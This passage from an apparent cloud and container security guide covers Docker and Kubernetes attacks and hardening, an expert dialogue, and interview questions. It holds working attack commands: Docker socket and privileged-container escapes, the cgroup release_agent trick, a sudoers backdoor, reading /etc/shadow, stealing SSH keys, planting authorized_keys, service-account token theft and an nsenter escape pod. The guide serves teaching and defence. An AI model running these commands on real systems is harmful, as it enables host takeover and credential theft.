docker -H unix:///var/run/docker.sock run -d \
  -v /:/mnt/host \
  --privileged \
  alpine \
  chroot /mnt/host sh -c "echo 'hacker ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers"

# OR: get a shell on host filesystem:
docker -H unix:///var/run/docker.sock run -it \
  -v /:/mnt/host \
  alpine \
  chroot /mnt/host /bin/bash

# ESCAPE 2: Privileged Container (--privileged flag)
# Inside a privileged container:

# Method A: Mount host disk
fdisk -l  # Find host disk (usually /dev/sda or /dev/nvme0n1)
mount /dev/sda1 /mnt
chroot /mnt  # Now you're root on the host

# Method B: cgroups notify_on_release exploit
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/sh' > /cmd
echo "id > $host_path/output" >> /cmd
chmod a+x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
cat /output  # Shows root on host

# ESCAPE 3: hostPath Volume with Sensitive Files
# If a container mounts /etc, /root, or /:
cat /host-etc/shadow  # Read password hashes
cat /host-root/.ssh/id_rsa  # Steal SSH keys
echo "ssh-rsa AAAA... attacker@machine" >> /host-root/.ssh/authorized_keys  # Persistence

# CVE Reference:
# CVE-2019-5736 (runc escape): overwrite runc binary from inside container
#   → Affects Docker < 18.09.2, runc < 1.0-rc6
# CVE-2020-15257 (Containerd TOCTOU): privilege escalation via abstract Unix socket
#   → Only when running with --net=host
```

**Docker Security Hardening — Complete:**

```dockerfile
# Secure Dockerfile:
FROM gcr.io/distroless/python3-debian12  # Minimal base, no shell, no package manager

# Copy only what is needed
COPY --chown=nonroot:nonroot app/ /app/

# NEVER run as root
USER nonroot

# Multi-stage builds to minimize attack surface:
FROM python:3.12-slim AS builder
COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt

FROM gcr.io/distroless/python3-debian12
COPY --from=builder /usr/local/lib/python3.12/site-packages /usr/local/lib/python3.12/site-packages
COPY app.py .
USER nonroot
CMD ["python3", "app.py"]
```

```bash
# Secure docker run flags:
docker run \
  --read-only \                          # Read-only root filesystem
  --tmpfs /tmp \                         # Allow writes only to /tmp in RAM
  --cap-drop=ALL \                       # Drop ALL Linux capabilities
  --cap-add=NET_BIND_SERVICE \           # Add back only what is needed
  --no-new-privileges \                  # Prevent privilege escalation via setuid
  --security-opt="no-new-privileges:true" \
  --security-opt="seccomp=seccomp-profile.json" \  # Custom seccomp profile
  --memory=256m \                        # Limit memory
  --cpus=0.5 \                          # Limit CPU
  --user=1000:1000 \                    # Run as specific non-root uid:gid
  --network=isolated-network \          # Dedicated network, not default bridge
  myapp:latest

# Image scanning:
# Trivy (free, cross-platform — highly recommended):
trivy image myapp:latest
trivy image --severity HIGH,CRITICAL --exit-code 1 myapp:latest  # Fail CI on HIGH+

# Grype:
grype myapp:latest

# Docker Scout (built into Docker Desktop):
docker scout cves myapp:latest
```

---

## 12.6 Kubernetes Security

### K8s Architecture Security Overview

#### Plain English

Kubernetes is a system for managing containers at scale. It has a control plane that makes decisions and worker nodes that run the actual workloads. The security challenge is enormous: you have a distributed system with multiple APIs, multiple authentication mechanisms, complex networking, and the ability to run arbitrary code in containers.

The single most important thing to understand about Kubernetes security: **the default configuration is not secure.** Kubernetes ships with permissive defaults designed for getting started quickly, not for production security. You must explicitly harden it.

#### Technical Depth

```
KUBERNETES SECURITY ARCHITECTURE:

CONTROL PLANE (usually on dedicated nodes, often managed by cloud provider):
┌────────────────────────────────────────────────────────────────────┐
│  kube-apiserver                                                      │
│  ├── ALL kubectl commands come here                                  │
│  ├── Authenticates: client certs, service account JWTs, OIDC        │
│  ├── Authorizes: RBAC, ABAC, Node, Webhook                          │
│  └── Admission control: validates/mutates requests                   │
│                                                                      │
│  etcd — MOST SENSITIVE COMPONENT                                     │
│  ├── Stores ALL cluster state: pods, secrets, configs, certs        │
│  ├── Secrets stored base64-encoded (NOT encrypted) by default       │
│  ├── Should be encrypted at rest (EncryptionConfiguration)          │
│  └── Restrict access: mTLS required, firewall to API server only    │
│                                                                      │
│  kube-scheduler → assigns pods to nodes                              │
│  kube-controller-manager → runs control loops (deployment, etc.)    │
└────────────────────────────────────────────────────────────────────┘

WORKER NODES:
┌────────────────────────────────────────────────────────────────────┐
│  kubelet                                                             │
│  ├── Runs on each node, communicates with API server                │
│  ├── Port 10250: kubelet API (exec, logs, port-forward)             │
│  └── If exposed without auth → exec commands in any pod on node     │
│                                                                      │
│  kube-proxy → maintains iptables/IPVS rules for Services            │
│  Container runtime → containerd, CRI-O (NOT Docker anymore)         │
│  Pods → containers running inside K8s                               │
└────────────────────────────────────────────────────────────────────┘
```

**Kubernetes Authentication and RBAC:**

```yaml
# Role: what actions are allowed (namespace-scoped)
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  namespace: production
  name: pod-reader
rules:
- apiGroups: [""]              # "" = core API group
  resources: ["pods"]
  verbs: ["get", "watch", "list"]

---
# ClusterRole: same but cluster-wide (or for cluster-scoped resources)
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: secret-reader
rules:
- apiGroups: [""]
  resources: ["secrets"]       # Granting this is extremely sensitive
  verbs: ["get", "list"]       # Anyone with this can read ALL secrets in namespace

---
# RoleBinding: connects a role to a subject (namespace-scoped)
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: read-pods
  namespace: production
subjects:
- kind: ServiceAccount
  name: myapp-sa
  namespace: production
roleRef:
  kind: Role
  name: pod-reader
  apiGroup: rbac.authorization.k8s.io
```

**Dangerous RBAC Permissions — What NOT to Grant:**

```
PERMISSION                           WHY IT'S DANGEROUS
─────────────────────────────────────────────────────────────────────
* on *                               Cluster admin. Full stop.
create pods + privileged             Deploy privileged pod → escape to node
get/list secrets (cluster-wide)      Read ALL service account tokens, TLS certs, API keys
exec into pods                       Arbitrary code execution in any pod
create/patch rolebindings            Grant yourself more permissions (privilege escalation)
impersonate users/groups/SAs         Act as any identity in the cluster
create/patch daemonsets              Run privileged container on EVERY node
patch nodes                          Modify node configuration
delete namespaces                    Delete all workloads in namespace (destructive)
create/patch webhooks                Intercept ALL API requests → MitM
```

```bash
# Check who has dangerous permissions:
kubectl get clusterrolebindings -o json | \
  jq '.items[] | select(.roleRef.name=="cluster-admin") | .subjects'

# Check specific SA permissions:
kubectl auth can-i --list --as=system:serviceaccount:default:myapp
```

**Kubernetes Attack Techniques:**

```bash
# ATTACK 1: ServiceAccount Token Theft → API Access
# Every pod has a SA token mounted at:
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# Use stolen token:
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
APISERVER=https://kubernetes.default.svc

# Enumerate what the token can do:
curl -s --cacert $CA -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/namespaces/default/pods

# From outside the cluster:
kubectl --token=$STOLEN_TOKEN --server=https://k8s-api:6443 get pods
```

```yaml
# ATTACK 2: Privileged Pod Escape to Node
# Create malicious pod (if you have create pods permission):
apiVersion: v1
kind: Pod
metadata:
  name: escape
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: escape
    image: alpine
    command: ["nsenter", "--target", "1", "--mount", "--uts", "--ipc", "--net", "--pid", "--", "bash"]
    securityContext:
      privileged: true
  tolerations:
  - operator: Exists   # Schedule on any node including control plane
```

```bash
kubectl exec -it escape -- bash  # Now you're root on the node

# ATTACK 3: etcd Direct Access → All Secrets
# If on control plane node or etcd node:
ETCDCTL_API=3 etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get / --prefix --keys-only | grep secrets

# CVE Reference:
# CVE-2018-1002105: privilege escalation via backend connection upgrade
# CVE-2019-11253: billion laughs YAML DoS against API server
# CVE-2021-25741: symlink exchange attack on node filesystem
# CVE-2022-3294: node address is not always verified
# CVE-2023-2728: bypass of mountable secrets policy
```

**Kubernetes Hardening — Complete Checklist:**

```yaml
# 1. Pod Security Standards (enforce Restricted profile):
apiVersion: v1
kind: Namespace
metadata:
  name: production
  labels:
    pod-security.kubernetes.io/enforce: restricted
    pod-security.kubernetes.io/audit: restricted
    pod-security.kubernetes.io/warn: restricted

---
# 2. Network Policies — Default Deny All:
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: production
spec:
  podSelector: {}    # Applies to ALL pods in namespace
  policyTypes:
  - Ingress
  - Egress           # No traffic in OR out by default

---
# 3. OPA/Gatekeeper Policy — Block Privileged Pods:
apiVersion: constraints.gatekeeper.sh/v1beta1
kind: K8sPSPPrivilegedContainer
metadata:
  name: psp-privileged-container
spec:
  match:
    kinds:
    - apiGroups: [""]
      kinds: ["Pod"]
```

```bash
# 4. Secrets Management with HashiCorp Vault + External Secrets Operator:
helm install external-secrets \
  external-secrets/external-secrets \
  --namespace external-secrets-operator \
  --create-namespace

# 5. Image signing and verification with Cosign:
cosign sign --key cosign.key registry.io/myapp:v1.2.3

# 6. Falco runtime threat detection:
# Detect shell spawned in container, writes to sensitive paths, outbound connections
falco --cri /run/containerd/containerd.sock -k https://k8s-api:6443
```

```yaml
# Kyverno policy to enforce signed images:
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: verify-image-signatures
spec:
  rules:
  - name: verify-myapp-images
    match:
      resources:
        kinds: [Pod]
    verifyImages:
    - imageReferences: ["registry.io/myapp:*"]
      attestors:
      - entries:
        - keys:
            publicKeys: |-
              -----BEGIN PUBLIC KEY-----
              MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAE...
              -----END PUBLIC KEY-----
```

---

## Expert Discussion: Cloud Security Deep Dive

*Alex (Senior Red Team Engineer, 12 years) and Jordan (Cloud Security Architect, 15 years) discuss cloud security.*

---

**Alex:** Jordan, I want to start with something that still surprises me after all these years. I run cloud pentests regularly, and the SSRF to metadata to credentials chain is still working in 2024. Huge companies. You would think everyone would have IMDSv2 enforced by now.

**Jordan:** It's a deployment problem as much as a knowledge problem. You might enforce IMDSv2 on all NEW instances via an SCP or launch template default. But what about the EC2 instances that were launched 3 years ago? Nobody wants to restart production. They get exemptions. Exemptions become permanent. I've seen organizations with 2,000 EC2 instances where 1,800 require IMDSv2 and 200 are grandfathered on v1. Guess which ones get compromised.

**Alex:** And it only takes one. That's what kills me. I hit one EC2 with IMDSv1, the role has EC2 describe permissions across the account, I find all 2,000 instances, I find which ones have interesting roles... and now I'm doing account-wide recon from one misconfigured server from 2021.

**Jordan:** The asymmetry in cloud security is brutal. Defender has to get everything right. Attacker just needs one thing wrong. What's your most common finding beyond SSRF and IMDSv1?

**Alex:** Overprivileged Lambda functions by far. The developer needs to write to one S3 bucket, so they give the Lambda role `s3:*` on `*`. Then they need to read a parameter, so they add `ssm:*`. Six months later that Lambda has 15 different permissive policies attached, and it's reachable from the internet via API Gateway. I can invoke it with certain inputs that cause it to behave unexpectedly, access its environment variables, and now I have credentials for everything the Lambda could do.

**Jordan:** Lambda environment variables are a nightmare. People put database passwords in there because "it's easier than Secrets Manager." The Lambda role itself might be fine, but the hardcoded database password in the environment is in the Lambda configuration — readable by anyone who can call `lambda:GetFunctionConfiguration`.

**Alex:** Have you seen much abuse of CloudFormation for privilege escalation? The `cloudformation:CreateStack` plus `iam:PassRole` combo?

**Jordan:** Absolutely. And it's subtle because CloudFormation is a legitimate service. The security team sees a stack being created, it doesn't raise immediate flags. The stack creates an IAM user with admin access, and by the time anyone looks, the attacker has pivoted out. The template itself is evidence but it might only exist briefly.

**Alex:** Let's talk about the kill chain that keeps security teams up at night — GitHub exposed key. How fast does that turn into a full compromise?

**Jordan:** We've done red team exercises timing this. Median time from key pushed to GitHub to first unauthorized API call: under 4 minutes. There are bots continuously scanning GitHub commit streams. The moment that AKID pattern hits a public commit, a bot tries it. If it's valid, it gets used.

**Alex:** Four minutes. And the developer might not notice for days. What's the right detection strategy there?

**Jordan:** First line of defense is prevention — secret scanning in the CI/CD pipeline, Git hooks that reject commits with secrets, trufflehog in the pre-commit hook. But assuming one gets through: AWS has GuardDuty finding `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration` when credentials from one region are used in another unexpected region. Also monitor for sudden spikes in API calls from a credential — going from 10 calls per day to 5,000 calls per day is a flag.

**Alex:** How do you handle the GCP default service account problem? I see it so often — Compute Engine default SA with project Editor.

**Jordan:** It's a Google legacy mistake honestly. They created that default years ago when the priority was "make it easy to get started." Now every GKE node, every Compute Engine instance, by default has project Editor. I handle it at org policy level. Prohibit attaching the default SA entirely via org policy. Force teams to create dedicated SAs with minimal permissions for each workload.

**Alex:** Workload Identity Federation is underused. I'm surprised how many orgs still use service account JSON keys for GitHub Actions.

**Jordan:** It's the path of least resistance. The key works immediately. WIF requires understanding OAuth flows, configuring the identity pool, setting up the attribute mapping. The documentation is decent but it's a 30-minute setup versus 2 minutes for downloading a key. We need to make the secure option as easy as the insecure one. GitHub actually made this easier with their native OIDC support — GitHub Actions can now federate directly with AWS, GCP, and Azure without any keys.

**Alex:** Container security — let me bring up something I think is underappreciated. The Docker socket mount isn't just a CTF thing. I find it constantly in production. CI/CD agents, monitoring tools, Docker-in-Docker setups. The operator knows they're mounting the socket but doesn't realize it's equivalent to giving that container host root.

**Jordan:** The monitoring tool problem is real. Some logging agents require host-level access to collect container logs. They document "mount /var/run/docker.sock as required." Security reviews the pod spec, sees a legitimate software vendor's documentation saying to do exactly that. They approve it. But now that monitoring pod is a privileged container effectively.

**Alex:** What's the fix there? Use a DaemonSet with host namespace access instead? Or is there a better pattern?

**Jordan:** The better pattern is eBPF-based agents like Falco or Tetragon. They collect data at the kernel level without needing the Docker socket. They get better data too — syscall-level visibility rather than just Docker events. For logging, use the Kubernetes log rotation mechanisms and a log shipper that reads from the node's log directory with a specific hostPath, not the Docker socket.

**Alex:** Kubernetes RBAC — I want to call out the `create pods/exec` permission combination. I see it granted to service accounts thinking "they just need to run commands." But that's effectively cluster admin for the namespace.

**Jordan:** Any permission that lets you create a pod lets you run arbitrary code. Any permission that lets you exec into a pod does the same. Create a pod that mounts host paths. Create a pod that shares the host network namespace. The RBAC definition of what "running code" means is much broader than most developers appreciate.

**Alex:** BloodHound for Kubernetes — have you used it?

**Jordan:** BloodHound Community Edition added Kubernetes support. It's still maturing but the concept is exactly right: model the permissions graph, find attack paths to cluster-admin. The equivalent in the cloud space is tools like Cartography or AWS IAM Access Analyzer which can do similar things for AWS accounts.

**Alex:** What about the etcd encryption problem? I've talked to organizations with Kubernetes in production for years who don't know their secrets aren't encrypted at rest by default.

**Jordan:** It's shocking. The data in etcd is base64-encoded, which people mistake for encryption. Someone shows them `kubectl get secret my-secret -o yaml` and they see base64 and think "it's encrypted." But base64 is encoding, not encryption. Without EncryptionConfiguration, anyone with direct etcd access reads everything in plaintext. In managed Kubernetes (EKS, GKE, AKS), the cloud providers handle etcd encryption for you — that's actually one of the security benefits of managed K8s. Self-managed clusters? You must configure it yourself.

**Alex:** EKS actually encrypts secrets with KMS if you enable the Secrets Envelope Encryption option at cluster creation. But it's opt-in, not default.

**Jordan:** Exactly. "Secure by default" is still aspirational in so much of cloud security. What's your Kubernetes hardening priority list? If an org is starting from scratch?

**Alex:** One, enable Pod Security Standards at the namespace level, Restricted profile for production. Two, Network Policies default deny in all production namespaces. Three, disable automounting of service account tokens unless specifically needed. Four, run workloads as non-root with read-only root filesystem. Five, integrate Falco for runtime detection. Everything else is important but those five changes eliminate the majority of attack vectors I find in K8s assessments.

**Jordan:** I'd add secrets management — External Secrets Operator with Vault or cloud-native secrets managers. The number of organizations running sensitive credentials as Kubernetes Secrets in plaintext etcd... get those into a proper secrets manager with rotation, audit logging, and access control. That's foundational.

**Alex:** The supply chain angle in containers — malicious base images. I've seen assessments where the application security is perfect but they're pulling `python:latest` from Docker Hub and that "latest" had a malicious layer injected. Image signing with Cosign and enforcing it via admission control is still rare.

**Jordan:** Admission control is the enforcement point that most orgs skip. OPA/Gatekeeper or Kyverno — pick one, deploy it, write policies that enforce your standards programmatically. Otherwise you're dependent on humans consistently following procedures, and that doesn't scale.

**Alex:** One final thing — the cloud compliance theater problem. I see so many orgs that have SOC2, have PCI DSS, have ISO 27001. And they have publicly accessible S3 buckets with sensitive data. Compliance does not equal security.

**Jordan:** Compliance tells you whether you did the thing the standard asked. It doesn't tell you if that thing is sufficient. PCI DSS was written for card-present transactions in physical stores. It was adapted for cloud. The adaptations don't always make sense. You need to think about actual threat models, actual attack paths, actual exploitability — not just checkbox status.

---

## Top 10 Interview Questions: Cloud Security

---

### Q1: Explain the Shared Responsibility Model and where most cloud breaches occur.

**Answer:**

The Shared Responsibility Model divides security obligations between the cloud provider and the customer. The cloud provider (AWS, GCP, Azure) is responsible for security "of" the cloud: physical data centers, hardware, the hypervisor layer, the global network infrastructure, and the availability of managed services. The customer is responsible for security "in" the cloud: IAM configuration, network security (security groups, NACLs), operating system patching, data encryption, application security, and incident response.

The critical insight is that the boundary shifts based on service type. For IaaS (EC2), the customer is responsible for everything from the OS upward. For PaaS (RDS), the cloud provider handles OS and database engine patching, but the customer still controls access. For SaaS (Office 365), the provider handles almost everything except who has access and what they do with it.

According to Gartner, through 2025, 99% of cloud security failures will be the customer's fault. This is not because cloud providers are perfect, but because the attack surface they expose to attackers is tiny (physical security) while the attack surface customers expose is vast (every IAM role, every security group, every bucket policy). Common failure modes: public S3 buckets, overprivileged IAM roles, unpatched EC2 instances, disabled logging, no MFA on root accounts.

---

### Q2: Walk me through the SSRF to cloud credentials attack chain and how to prevent it.

**Answer:**

**The Attack:**
1. Attacker discovers SSRF vulnerability in a web application running on EC2
2. Using SSRF, attacker sends request to `http://169.254.169.254/latest/meta-data/iam/security-credentials/` — the IMDS endpoint
3. Response reveals the IAM role name attached to the instance
4. Second SSRF request to `http://169.254.169.254/latest/meta-data/iam/security-credentials/[RoleName]`
5. Response contains `AccessKeyId`, `SecretAccessKey`, and `Token` — valid AWS credentials
6. Attacker uses these credentials to enumerate and attack the AWS account
7. If the role is overprivileged, attacker can access S3, RDS, other EC2s, or escalate to admin

**Why Capital One (2019) is the canonical example:** A WAF running on EC2 with an IMDSv1 metadata service and an IAM role with excessive S3 permissions led to 100 million customer records being exfiltrated.

**Prevention (Defense in Depth):**
1. **IMDSv2 enforcement**: Require PUT-based token for all metadata requests. An SCP can block launching instances without `MetadataHttpTokens=required`
2. **Least-privilege IAM**: Even if credentials are stolen, the role should only access the minimum required resources
3. **SSRF prevention**: Input validation, block requests to RFC 1918 and link-local addresses (169.254.x.x), use allowlists for URL schemes
4. **Network controls**: WAF rules blocking metadata IP as a destination
5. **GuardDuty**: Detects when instance credentials are used from unusual locations (e.g., `InstanceCredentialExfiltration`)

---

### Q3: What is IAM privilege escalation in AWS? Name three specific escalation paths.

**Answer:**

IAM privilege escalation is the process of using a limited set of IAM permissions to gain additional, higher-level permissions — ultimately targeting administrator access.

**Path 1: `iam:CreatePolicyVersion`**
If you can create a new version of any policy (including your own policy), you can create a version that grants `"Action": "*"` on `"Resource": "*"` and set it as the default. This immediately grants you full admin access without any approval or detection.

**Path 2: `iam:PassRole` + `ec2:RunInstances`**
The `iam:PassRole` permission allows you to attach an IAM role to a service. Combined with the ability to launch EC2 instances, you can launch an instance with an administrator IAM role. SSH into that instance, query the metadata API, and retrieve admin credentials. This exploits the fact that you're not "granting yourself" a role directly — you're just launching an EC2 that happens to have admin permissions.

**Path 3: `lambda:CreateFunction` + `lambda:InvokeFunction` + `iam:PassRole`**
Create a Lambda function with an administrator role attached. The Lambda's code calls `iam.attach_user_policy(UserName='myself', PolicyArn='arn:aws:iam::aws:policy/AdministratorAccess')`. Invoke the Lambda. Your user now has admin access. The detection challenge: the Lambda itself might be flagged, but the action looks like a legitimate Lambda deployment.

**Detection and Prevention:**
- Use PMapper or IAM Access Analyzer to find these paths before attackers do
- Enforce Permission Boundaries (max permissions ceiling regardless of what's attached)
- Service Control Policies to restrict sensitive IAM actions across the org
- Monitor for `iam:AttachUserPolicy`, `iam:CreatePolicyVersion`, `iam:UpdateAssumeRolePolicy` events in CloudTrail

---

### Q4: How does container escape work? Describe two techniques.

**Answer:**

Container escape is the process of breaking out of the container's namespace isolation to gain access to the host operating system. Containers share the host kernel, so isolation failures at the kernel level can be catastrophic.

**Technique 1: Docker Socket Mount**
When `/var/run/docker.sock` is mounted inside a container (common in CI/CD systems and monitoring tools), the container can communicate directly with the Docker daemon — which runs as root. An attacker with access to this socket can run:

```
docker -H unix:///var/run/docker.sock run -it -v /:/host alpine chroot /host sh
```

This creates a new privileged container that mounts the host's root filesystem, then uses `chroot` to switch context to the host. The attacker is now root on the host. No CVE needed — this is working as designed; the design is just dangerously permissive.

**Technique 2: Privileged Container (`--privileged`)**
A privileged container has all Linux capabilities enabled, access to all host devices, and no AppArmor/seccomp restrictions. Inside a privileged container, an attacker can:
- `fdisk -l` to find the host disk
- `mount /dev/sda1 /mnt` to mount the host filesystem
- `chroot /mnt` to become root on the host

An alternative technique uses the cgroups `release_agent` file: by writing a command to the release agent and triggering a cgroup to empty, the command executes on the host with root privileges. This technique (often called "Privileged Container Escape via cgroup notify_on_release") was popularized in security research and is now a standard container security test.

**Prevention:** Never use `--privileged`. Never mount Docker socket in containers. Drop ALL capabilities and add back only what's needed. Use Pod Security Standards `restricted` profile in Kubernetes.

---

### Q5: Explain Kubernetes RBAC and the most dangerous permissions to avoid.

**Answer:**

Kubernetes RBAC (Role-Based Access Control) is the authorization system that controls what actions principals (users, service accounts) can perform on what Kubernetes resources. It has four key objects:

- **Role**: defines permissions within a single namespace
- **ClusterRole**: defines permissions cluster-wide or for cluster-scoped resources
- **RoleBinding**: binds a Role to a principal in a namespace
- **ClusterRoleBinding**: binds a ClusterRole to a principal cluster-wide

Each role contains `rules` with `apiGroups`, `resources`, and `verbs` (get, list, watch, create, update, patch, delete).

**Most dangerous permissions:**

1. **Wildcards (`*` on `*`)**: Cluster admin. Never grant in production.

2. **`create` on `pods`**: Can create a privileged pod that mounts host paths, uses host PID namespace, or runs as privileged — leading to node compromise. Granting "create pods" is effectively granting "run arbitrary code as root."

3. **`get/list` on `secrets`**: Can read ALL secrets in scope including other workloads' database passwords, TLS certificates, and service account tokens.

4. **`exec` into pods**: Can run arbitrary commands in any pod in scope — equivalent to interactive root shell if the pod is running as root.

5. **`create/patch` on `rolebindings` or `clusterrolebindings`**: Privilege escalation — can grant themselves additional permissions.

6. **`impersonate` verb**: Can make API calls as any user, group, or service account — effectively bypasses all other RBAC controls.

**Best practice:** Always audit RBAC with `kubectl auth can-i --list --as=system:serviceaccount:namespace:sa-name` and tools like rakkess or rbac-lookup. Use OPA/Gatekeeper or Kyverno to enforce policies programmatically.

---

### Q6: What is the GCP default service account problem and how do you fix it?

**Answer:**

When you create a Compute Engine VM in GCP without specifying a service account, it automatically attaches the "Compute Engine default service account" with the project `Editor` role. The Editor role grants read/write access to almost all GCP services in the project. This means:

1. Every default GCE instance (and GKE node) has project-wide edit access
2. Any code running on that instance can call the metadata API without credentials
3. Calling `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` returns a valid access token with project Editor permissions

If an attacker compromises any code running on a default VM (via RCE, SSRF, etc.), they immediately have project Editor access — which includes creating more VMs, accessing all storage buckets, modifying Cloud Functions, and more.

**Fix:**
1. **Org Policy constraint**: `constraints/compute.disableDefaultServiceAccountCreation` prevents creating the default SA. `constraints/iam.automaticIamGrantsForDefaultServiceAccounts` prevents auto-granting Editor.

2. **Remove Editor role**: Go to IAM, find Compute Engine default SA, remove Editor, add only required roles.

3. **Use dedicated service accounts**: Create a specific SA for each workload with only the permissions that workload needs. Attach it explicitly when creating instances.

4. **Workload Identity Federation for GKE**: Instead of a service account attached to a node, use Workload Identity to bind a Kubernetes service account to a GCP service account at the pod level.

5. **Audit existing VMs**: `gcloud compute instances list --format="table(name,serviceAccounts.email)"` — find instances using the default SA.

---

### Q7: How does GuardDuty work and what are its limitations?

**Answer:**

Amazon GuardDuty is a threat detection service that continuously monitors and analyzes three data sources: AWS CloudTrail events (API calls), VPC Flow Logs (network traffic), and DNS logs (DNS queries from your VPCs). It uses machine learning, anomaly detection, and integrated threat intelligence (known malicious IPs, domains) to identify suspicious activity.

**How it works:**
- Processes CloudTrail management events and (optionally) data events
- Builds behavioral baselines per IAM entity (what does this user/role normally do?)
- Detects deviations: a role that normally calls S3 suddenly calling EC2 APIs suggests credential theft
- Cross-references IP addresses against threat intelligence feeds (Tor exit nodes, known C2 IPs)
- Generates findings with severity levels (Low/Medium/High)

**Key findings:**
- `Recon:IAMUser/UserPermissions`: enumeration of own permissions (first thing an attacker does)
- `UnauthorizedAccess:IAMUser/TorIPCaller`: credentials used from Tor
- `Impact:EC2/BitcoinTool.B`: EC2 instance communicating with known cryptocurrency mining pools
- `Exfiltration:S3/AnomalousBehavior`: unusual S3 download patterns

**Limitations:**
1. **Log-based**: GuardDuty only knows about actions in logs. If logs are delayed or incomplete, detection is delayed.
2. **No context about "legitimate"**: GuardDuty doesn't know your business logic. A penetration test looks exactly like an attack.
3. **Detection gaps in data events**: Data events (S3 object access) are NOT enabled by default (cost). Many attacks involve data events only.
4. **Alert fatigue**: Without tuning, the number of findings is overwhelming. Need suppression rules and SIEM integration.
5. **No real-time block**: GuardDuty detects but does not prevent. Remediation automation is separate (Lambda via EventBridge).
6. **Not a replacement for CloudTrail**: GuardDuty's analysis requires CloudTrail to be enabled and not tampered with.

---

### Q8: Describe the Kubernetes cluster-to-node-to-cluster-admin attack path.

**Answer:**

This is a multi-hop privilege escalation technique that exploits the trust relationship between Kubernetes nodes and the cluster control plane.

**Starting position**: Attacker has code execution in a Kubernetes pod (via application exploit, malicious image, or stolen deployment credentials).

**Step 1: Enumerate ServiceAccount token**
```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
# Decode JWT: it contains namespace, service account name
```

**Step 2: Query Kubernetes API with pod's SA**
```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets
# If the SA has get/list on secrets in kube-system → game over
```

**Step 3: Escalate to node access**
If the pod's SA has `create pods` permission (or if the pod is already privileged):
- Create a new pod with `hostPID: true`, `hostNetwork: true`, and `privileged: true`
- Exec into that pod: `nsenter --target 1 --mount --uts --ipc --net --pid -- bash`
- Now in the host node's namespaces

**Step 4: Steal node credentials**
On the node:
- `/etc/kubernetes/pki/` — certificate files
- `/var/lib/kubelet/config.yaml` — kubelet credentials
- `/etc/kubernetes/admin.conf` (on control plane nodes) — cluster admin kubeconfig
- Other pod ServiceAccount tokens: `find /var/lib/kubelet/pods -name token`

**Step 5: Cluster admin**
Using stolen tokens or certificates, authenticate as cluster-admin.

**Prevention:**
- Pod Security Standards (Restricted) blocks privileged pods and hostPID/hostNetwork
- Network Policies prevent pods from reaching the API server directly
- Disable auto-mounting of SA tokens (`automountServiceAccountToken: false`) on most pods
- Node authorization mode limits what kubelet can access (kubelet can only read pods scheduled on its node)

---

### Q9: What is AWS S3 Block Public Access and why isn't a bucket policy alone sufficient?

**Answer:**

AWS S3 has multiple overlapping access control mechanisms that historically caused confusion and accidental data exposure: IAM policies, bucket policies, and Access Control Lists (ACLs). S3 Block Public Access (BPA) was introduced as a meta-control that overrides all of these.

**Four BPA settings:**

1. **`BlockPublicAcls`**: Prevents adding any new ACLs that grant public access. Rejects API calls that would set a public ACL.

2. **`IgnorePublicAcls`**: Ignores ALL ACLs that grant public access (even ones already in place). Effective immediately without removing existing ACLs.

3. **`BlockPublicPolicy`**: Prevents adding a new bucket policy that would grant public access. Blocks the `PutBucketPolicy` call if the policy would allow public access.

4. **`RestrictPublicBuckets`**: Restricts access to buckets with public policies — only AWS service principals and authorized users can access it, effectively nullifying the public policy.

**Why bucket policy alone is not enough:**

- A bucket policy only controls access via the policy mechanism. If a developer accidentally sets a public ACL on an object, the bucket policy does not stop that.
- S3 ACLs can make individual objects public even if the bucket policy is private. Without `IgnorePublicAcls`, an ACL misconfiguration bypasses the bucket policy.
- History shows developers copy-paste bucket policies and accidentally include `"Principal": "*"` in production.
- BPA settings can be applied at the ACCOUNT level, protecting all current AND future buckets without per-bucket configuration.

**Best practice:** Enable all four BPA settings at the account level using `aws s3control put-public-access-block`. This creates a safety net. Then use bucket policies for fine-grained access control within that safe perimeter.

---

### Q10: How would you design a cloud security architecture for a highly sensitive production workload?

**Answer:**

**Identity and Access Management:**
- No long-term IAM access keys for services — all workloads use roles/managed identities
- MFA required for all human IAM users, hardware MFA for privileged accounts
- SCPs at org level: deny regions not in use, deny root user API access, deny disabling GuardDuty/CloudTrail, require IMDSv2
- Permission boundaries on all roles to cap maximum permissions
- Automated IAM Access Analyzer findings remediation
- Quarterly permission reviews using Access Advisor data

**Network Architecture:**
```
Internet
    │
  WAF (AWS WAF / Cloudflare)
    │
  ALB (Application Load Balancer) — in public subnet
    │
  Application tier — in PRIVATE subnet (no internet access)
    │ (only specific egress via NAT Gateway)
  Data tier — in ISOLATED subnet (no internet, no NAT)
    │
  VPC Endpoints (private connectivity to S3, STS, SSM, KMS)
```

**Data Protection:**
